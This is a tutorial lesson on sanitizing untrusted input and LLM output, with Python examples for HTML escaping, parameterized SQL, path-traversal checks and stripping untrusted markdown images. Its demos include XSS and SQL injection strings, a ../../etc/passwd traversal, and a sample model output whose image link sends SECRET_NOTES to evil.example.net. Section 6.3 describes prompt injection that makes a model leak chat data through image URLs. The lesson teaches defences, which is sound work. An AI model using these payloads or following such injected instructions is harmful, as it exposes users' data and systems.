# Sanitization

*AI Engineer › Security › Application Security* · Full Access

Source: https://algorithmxlr8.io/ai/engineering/home/security/sanitization

Input Validation covered in the previous lesson rejected input that does not match an expected format. This lesson covers Sanitization which makes accepted input safe for the exact place it will be used such as an HTML page a database query a file path or an LLM generated answer shown in a browser.

![Raw user input containing potentially dangerous characters or code sanitization cleaning that input before it ever touches the rest of the system safe neutralized input flowing through every later stage](../images/sanitization/1785975792514-589473947.png)

*This is exactly what sanitization does: cleaning raw input to neutralize dangerous content before it can cause harm anywhere downstream.*

---

## 1. Introduction

### 1.1 What is it?

Sanitization makes untrusted data safe for a specific context. It either escapes special characters so they are treated as plain text or removes elements that are not on an allowlist. The right technique depends on where the data goes: HTML escaping for web pages parameterized queries for SQL and path checks for file names.

### 1.2 Why does it exist?

Input Validation covered in the previous lesson rejects input that does not match an expected format. Sanitization exists for a different purpose: a comment or a chatbot answer can be perfectly valid text and still contain characters that a browser database or shell would treat as code.

### 1.3 Why should you learn it?

Injection bugs such as XSS remain among the most common web vulnerabilities and AI apps add a new source of untrusted text: model output. An LLM answer that includes HTML or a markdown image link can attack your own users if you render it without sanitizing. Knowing which defence fits which context prevents these bugs.

---

## 2. Real-World Story & Problem It Solves

### 2.1 Real-life example

> 💡 **Real-life example**
> 
> A librarian carefully removes a hidden razor blade from between the pages of an otherwise perfectly acceptable book before shelving it rather than rejecting the whole book. Sanitization does that same careful cleaning on user input before it reaches the rest of the system.

### 2.2 Business problem

> 💡 **Business problem**
> 
> A team's input validation accepted a user's comment as valid text but the comment contained script code that ran when the page displayed it to other users. Escaping the comment when rendering it into HTML turned the script into harmless visible text while still showing the legitimate comment.

### 2.3 Why this concept is needed

> 💡 **Why this concept is needed**
> 
> Input Validation covered earlier checks format. Sanitization is needed separately since even correctly formatted input can carry genuinely dangerous content that validation alone would never catch.

---

## 3. Core Concepts

### 3.1 Key terminology

| Term | Meaning |
|---|---|
| Output encoding (escaping) | Converting special characters into a safe literal form for one context such as turning < into < in HTML |
| Stripping | Removing dangerous tags attributes or characters entirely |
| Allowlisting | Allowing only known-safe tags characters or patterns through and dropping everything else |
| Context | Where the data ends up: HTML body HTML attribute JavaScript URL SQL shell or file path. Each needs its own rules |
| Parameterized query | A database query where user values are sent separately from the SQL text so they can never change the query |

### 3.2 Fundamental principles

Input Validation covered in the previous lesson rejects input that does not match an expected format. Sanitization makes accepted input safe for its destination. The key principle is context: escaping that is safe for HTML does nothing for SQL and the SQL defence is not escaping at all but parameterized queries. A common pattern is to validate on input store the original data and encode it at output time for the place where it is shown.

![Input Validation covered earlier rejecting input that does not match an expected format compared with Sanitization cleaning and neutralizing input even when it is otherwise accepted](../images/sanitization/1785975794544-859247204.png)

*This comparison shows exactly how sanitization complements validation handling a different kind of risk.*

### 3.3 Important components

- Output encoding for HTML attributes JavaScript and URLs using well-tested library functions.
- Allowlist HTML sanitizers for the rare case where users may submit rich text.
- Parameterized queries for databases and argument lists instead of shell strings for commands.
- Path checks that resolve a file name and confirm it stays inside the allowed folder.
- Output sanitization for LLM responses before rendering them as HTML or markdown.

---

## 4. How It Works

### 4.1 Step-by-step workflow

> 💡 **Step-by-step workflow**
> 
> - Untrusted data arrives from a user a file an external API or an LLM.
> - Validation checks the format and rejects clearly bad input.
> - At the point of use the data is encoded or cleaned for that specific context such as HTML SQL a file path or a shell.
> - The safe result is rendered stored or executed. Anything that cannot be made safe is rejected.

### 4.2 Internal processing

Raw input enters the system and is validated. Just before it is used the right sanitizer for that context escapes or strips dangerous content and the cleaned result is used safely.

![Raw user input enters the system with unknown unchecked content sanitization removing or escaping any potentially dangerous characters or code checking if the sanitized input is now safe to use in storage display or further processing the cleaned input proceeding safely through the rest of the system if yes additional sanitization or rejection handling the remaining risk if still risky](../images/sanitization/1785975796128-852044534.png)

*This flow is exactly the practical process behind cleaning raw input into something safe to use throughout a system.*

### 4.3 Data flow

Sanitization matters as a complement to input validation because some input is valid in format but still dangerous if used directly. It neutralizes risk without rejecting otherwise legitimate input. It directly prevents XSS and along with parameterized queries prevents SQL Injection. Both attacks are covered in Module 3.

![Why sanitization matters as a complement to input validation including some input being valid in format but still dangerous if used directly neutralizing risk without rejecting otherwise legitimate input and directly preventing attacks like XSS and SQL Injection both covered later](../images/sanitization/1785975797900-887295590.png)

*Recognizing these benefits together is exactly why sanitization matters as a distinct step from input validation.*

---

## 5. Architecture & System Design

### 5.1 Architecture diagram

User input or model output enters the system from an untrusted source. Validation runs at the boundary and the data is stored in its original form. When the data is rendered into a page used in a query or written to disk a context specific sanitizer encodes or cleans it so it is treated as data and never as code.

![User input entering the system from an untrusted external source a sanitization layer escaping or stripping dangerous characters before storage or display cleaned neutralized input getting stored or rendered safely dangerous code never executing since it was neutralized before reaching that stage](../images/sanitization/1785975799450-55603291.png)

*This end-to-end view is exactly how sanitization prevents dangerous content from ever executing downstream.*

### 5.2 Component interaction

- The next lesson covers CORS which controls which other websites may read responses from your API in a browser.
- It directly prevents XSS and works alongside parameterized queries against SQL Injection both covered in Module 3.
- It complements Input Validation covered in the previous lesson handling a different kind of risk.

### 5.3 Scalability considerations

Sanitization runs efficiently on every piece of input adding minimal overhead relative to the significant risk it removes.

### 5.4 Where it fits in production

Sanitization runs at the point where data is used: template engines escape HTML on render database drivers handle parameters and file handlers check paths. Modern frameworks such as Jinja2 with autoescape and React escape text by default so the risky spots are places where developers bypass them.

---

## 6. Examples

### 6.1 Beginner example

Escaping HTML special characters before displaying a user comment. The example also shows why hand written escaping is risky: forgetting the single quote lets an attacker break out of a single quoted attribute. Python's html.escape handles all five special characters.

```python
import html

def naive_escape(text):
    for char, safe in {"<": "&lt;", ">": "&gt;", '"': "&quot;"}.items():
        text = text.replace(char, safe)
    return text

if __name__ == "__main__":
    comment = "Nice post! <script>alert('hacked')</script>"
    attribute_value = "x' onmouseover='alert(1)"
    print("Escaped comment:", html.escape(comment))
    print("Naive escape in a single quoted attribute:", f"<input value='{naive_escape(attribute_value)}'>")
    print("html.escape in a single quoted attribute:", f"<input value='{html.escape(attribute_value)}'>")

# Output:
# Escaped comment: Nice post! &lt;script&gt;alert(&#x27;hacked&#x27;)&lt;/script&gt;
# Naive escape in a single quoted attribute: <input value='x' onmouseover='alert(1)'>
# html.escape in a single quoted attribute: <input value='x&#x27; onmouseover=&#x27;alert(1)'>
```

### 6.2 Intermediate example

For SQL the right defence is a parameterized query not escaping. The unsafe function builds SQL with an f-string so the attack input changes the WHERE clause and returns every user. The safe version passes the value separately so it is only ever compared as text.

```python
import sqlite3

conn = sqlite3.connect(":memory:")
conn.execute("CREATE TABLE users (name TEXT, plan TEXT)")
conn.executemany("INSERT INTO users VALUES (?, ?)", [("asha", "free"), ("ravi", "pro")])

def find_user_unsafe(name):
    return conn.execute(f"SELECT name, plan FROM users WHERE name = '{name}'").fetchall()

def find_user_safe(name):
    return conn.execute("SELECT name, plan FROM users WHERE name = ?", (name,)).fetchall()

if __name__ == "__main__":
    attack = "x' OR '1'='1"
    print("String building:", find_user_unsafe(attack))
    print("Parameterized:  ", find_user_safe(attack))
    print("Normal lookup:  ", find_user_safe("ravi"))

# Output:
# String building: [('asha', 'free'), ('ravi', 'pro')]
# Parameterized:   []
# Normal lookup:   [('ravi', 'pro')]
```

### 6.3 Real-world production example

> 💡 **Real-world production example**
> 
> LLM chat apps that render markdown have been attacked through prompt injection. A malicious web page or document tells the model to output an image link whose URL contains private data from the chat. When the browser loads the image the data is sent to the attacker's server. Teams fixed this by sanitizing model output and only allowing images from trusted domains.

---

## 7. Code Implementation

### 7.1 Complete implementation

Here is a small set of context specific sanitizers: HTML encoding a path traversal check for uploads and a filter that removes markdown images from untrusted domains in LLM output.

```python
import html
import re
from pathlib import Path
from urllib.parse import urlparse

UPLOAD_DIR = Path("/srv/app/uploads").resolve()
ALLOWED_IMAGE_HOSTS = {"cdn.example.com"}

def for_html(text):
    return html.escape(text, quote=True)

def safe_upload_path(filename):
    target = (UPLOAD_DIR / filename).resolve()
    if not target.is_relative_to(UPLOAD_DIR):
        raise ValueError(f"blocked path traversal: {filename}")
    return target

MARKDOWN_IMAGE = re.compile(r"!\[([^\]]*)\]\(([^)\s]+)[^)]*\)")

def clean_llm_markdown(markdown):
    def replace(match):
        host = urlparse(match.group(2)).hostname or ""
        if host in ALLOWED_IMAGE_HOSTS:
            return match.group(0)
        return f"[image removed: {match.group(1) or 'untrusted source'}]"
    return MARKDOWN_IMAGE.sub(replace, markdown)

if __name__ == "__main__":
    print(for_html('<img src=x onerror="alert(1)">'))
    print(safe_upload_path("report.pdf"))
    try:
        safe_upload_path("../../etc/passwd")
    except ValueError as error:
        print(error)
    llm_output = ("Here is your summary. ![chart](https://cdn.example.com/c.png) "
                  "![logo](https://evil.example.net/p.png?data=SECRET_NOTES)")
    print(clean_llm_markdown(llm_output))

# Output:
# &lt;img src=x onerror=&quot;alert(1)&quot;&gt;
# /srv/app/uploads/report.pdf
# blocked path traversal: ../../etc/passwd
# Here is your summary. ![chart](https://cdn.example.com/c.png) [image removed: logo]
```

### 7.2 Code explanation

- for_html uses html.escape with quote=True so the result is safe in HTML text and in quoted attributes.
- safe_upload_path resolves the final path and rejects anything that escapes the upload folder such as ../../etc/passwd.
- clean_llm_markdown keeps images from the allowlisted CDN and replaces any other image link so model output cannot leak data through image URLs.
- Each function protects one context. There is no single sanitize function that is safe everywhere.

### 7.3 Best coding practices

- Sanitize for the specific context the data will be used in such as HTML SQL a shell or a file path.
- Prefer framework defaults such as template autoescaping and parameterized queries over hand written escaping.
- Treat LLM output as untrusted input before rendering it executing it or passing it to tools.

---

## 8. Libraries & Ecosystem

### 8.1 Popular libraries

- Python standard library: html.escape for HTML text and attributes and shlex.quote when a shell string cannot be avoided.
- MarkupSafe and Jinja2 autoescape for server rendered HTML.
- nh3 an allowlist HTML sanitizer for Python. The older bleach library is deprecated so new projects should use nh3. DOMPurify does the same job in the browser.

### 8.2 Frameworks

Web frameworks and ORMs such as Django SQLAlchemy and React escape or parameterize by default. Problems usually come from bypasses like Django's mark_safe React's dangerouslySetInnerHTML or raw SQL strings.

### 8.3 Tools

Static analysis tools such as Bandit and Semgrep flag risky patterns like SQL built with string formatting or subprocess calls with shell=True.

### 8.4 When to use each

Use Input Validation to reject malformed input. Use output encoding for plain text shown in HTML. Use an allowlist sanitizer only when rich HTML is truly needed. Use parameterized queries for SQL and path checks for files.

---

## 9. Advantages & Limitations

### 9.1 Benefits

- Lets the system accept legitimate input that contains special characters such as quotes or angle brackets.
- Neutralizes injection risk without rejecting otherwise legitimate input.
- Protects users from unsafe content in LLM output as well as user input.

### 9.2 Drawbacks

- Sanitization rules must be tailored to the specific context since one approach does not fit every situation.
- Overly aggressive sanitization can sometimes distort or lose legitimate content.

### 9.3 Trade-offs

Sanitization trades some added implementation complexity for the ability to safely accept a much wider range of legitimate input.

### 9.4 Common mistakes

- Applying a generic sanitization rule regardless of the specific context missing context-specific risks.
- Sanitizing only at input time and forgetting to also sanitize at display or use time.

---

## 10. Best Practices

### 10.1 Industry standards

Industry guidance such as the OWASP Cross Site Scripting Prevention Cheat Sheet recommends context aware output encoding and the OWASP SQL Injection Prevention Cheat Sheet recommends parameterized queries as the primary defence.

### 10.2 Optimization techniques

Use well-tested established sanitization libraries rather than writing custom logic prone to subtle gaps.

### 10.3 Performance recommendations

Encode at output using the framework's built-in escaping which is fast and avoids double encoding problems such as &lt; appearing on the page.

---

## 11. Real Company Usage

### 11.1 OWASP

The OWASP Top 10 lists Injection as one of the most critical web application risks and OWASP publishes free cheat sheets for XSS and SQL injection prevention.

### 11.2 OWASP LLM Top 10

The OWASP Top 10 for LLM Applications includes Improper Output Handling which covers passing model output to browsers shells or databases without sanitizing it.

### 11.3 Google

Google's security team promotes Trusted Types a browser feature that blocks unsafe assignments to DOM sinks such as innerHTML unless the value passed through an approved sanitizer.

### 11.4 React

React escapes text in JSX by default and names the bypass dangerouslySetInnerHTML so that unsafe HTML rendering is visible in code review.

### 11.5 Python ecosystem

Mozilla's bleach was the standard Python HTML sanitizer until it was deprecated in 2023 and nh3 built on the Rust ammonia library is now the common replacement.

### 11.6 Production architecture

A typical production architecture validates at the API boundary stores data unchanged uses parameterized queries everywhere renders through autoescaping templates or React and passes any user or model supplied HTML through an allowlist sanitizer before display.

---

## 12. Hands-on Project

### 12.1 Build a real-world application

Build a safe comment and chatbot display for a small web app.

### 12.2 Step-by-step implementation

1. List every place untrusted text is used: the HTML page a database query and a file name.
2. Apply html.escape for display a parameterized query for storage and a path check for uploads.
3. Test each with an attack string such as a script tag a quote based SQL payload and ../ in a file name.
4. Add a filter for LLM output that removes images or links to untrusted domains and confirm the output displays safely.

### 12.3 Production-ready approach

A production-ready approach uses well-tested context-specific sanitization libraries applied consistently at every input and output boundary.

---

## 13. Production Tips & Debugging

### 13.1 Common bugs

A common bug is sanitizing for the wrong context such as HTML escaping a value that is then used in a SQL query or a JavaScript string. Another is escaping twice which shows &lt; to users.

### 13.2 Debugging techniques

When a security issue is found verify sanitization was applied at every relevant boundary not just some.

### 13.3 Monitoring

Monitor for unusual input patterns that might indicate an attempted injection attack and use a Content Security Policy report endpoint to learn about blocked scripts.

### 13.4 Logging

Log suspicious input patterns that trigger sanitization supporting later security review.

### 13.5 Security

Sanitization is one layer. Add a Content Security Policy so that even if an XSS slips through the browser refuses to run inline scripts. XSS and SQL Injection are covered in detail in Module 3.

### 13.6 Cost optimization

Preventing an injection attack through sanitization avoids the potentially severe cost of a successful exploit.

---

## 14. Summary

### 14.1 Key takeaways

- Sanitization makes untrusted data safe for the exact context where it is used.
- Escape for HTML use parameterized queries for SQL and check paths for files.
- Treat LLM output as untrusted and sanitize it before rendering.

### 14.2 Important points to remember

- Sanitize specifically for the context input will be used in.
- Use well-tested libraries and framework defaults rather than custom logic.
- The next lesson covers CORS which controls which other websites may read responses from your API in a browser.

### 14.3 Quick revision

Sanitization makes user input and model output safe for the context where it is used through output encoding allowlist cleaning parameterized queries and path checks. The next lesson covers CORS which controls which other websites may read responses from your API in a browser.

